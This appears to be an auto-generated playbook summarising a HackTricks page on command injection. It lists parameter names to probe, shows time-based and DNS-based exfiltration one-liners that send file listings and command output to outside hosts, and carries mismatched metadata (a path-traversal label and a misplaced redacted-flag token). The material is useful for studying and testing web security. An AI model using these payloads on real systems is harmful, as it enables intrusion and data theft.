# Command Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4EFBB67E5021AE84`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/command-injection.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/command-injection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

A command injection permits the execution of arbitrary operating system commands by an attacker on the server hosting an application. As a result, the application and all its data can be fully compromised. The execution of these commands typically allows the attacker to gain unauthorized access or control over the application's environment and underlying system.

## Concept

A command injection permits the execution of arbitrary operating system commands by an attacker on the server hosting an application. As a result, the application and all its data can be fully compromised. The execution of these commands typically allows the attacker to gain unauthorized access or control over the application's environment and underlying system.

## Objective

Reproduce the documented solution for Command Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Parameters
- Time based data exfiltration
- DNS based data exfiltration

## Tools

wget, netcat, file

## Phases

### analysis: Parameters

Here are the top 25 parameters that could be vulnerable to code injection and similar RCE vulnerabilities (from link):

Documented artifact:
?cmd={payload}
?exec={payload}
?command={payload}
?<REDACTED_FLAG>
?ping={payload}
?query={payload}
?jump={payload}
?code={payload}
?reg={payload}
?do={payload}
?func={payload}
?arg={payload}
?option={payload}
?load={payload}
?process={payload}
?step={payload}
?read={payload}
?function={payload}
?req={payload}
?feature={payload}
?exe={payload}
?module={payload}
?payload={payload}
?run={payload}
?print={payload}

### exfiltration: Time based data exfiltration

Extracting data: char by char

Documented artifact:
swissky@crashlab▸ ~ ▸ $ time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
real    0m5.007s
user    0m0.000s
sys 0m0.000s

swissky@crashlab▸ ~ ▸ $ time if [ $(whoami|cut -c 1) == a ]; then sleep 5; fi
real    0m0.002s
user    0m0.000s
sys 0m0.000s

### exfiltration: DNS based data exfiltration

Based on the tool from https://github.com/HoLyVieR/dnsbin also hosted at dnsbin.zhack.ca Online tools to check for DNS based data exfiltration: dnsbin.zhack.ca pingb.in

**Expected:** 1. Go to http://dnsbin.zhack.ca/
2. Execute a simple 'ls'
for i in $(ls /) ; do host "$i.3a43c7e4e57a8d0e2057.d.zhack.ca"; done
...
$(host $(wget -h|head -n1|sed 's/[ ,]/-/g'|tr -d '.').sudo.co.il)

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/command-injection.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/command-injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
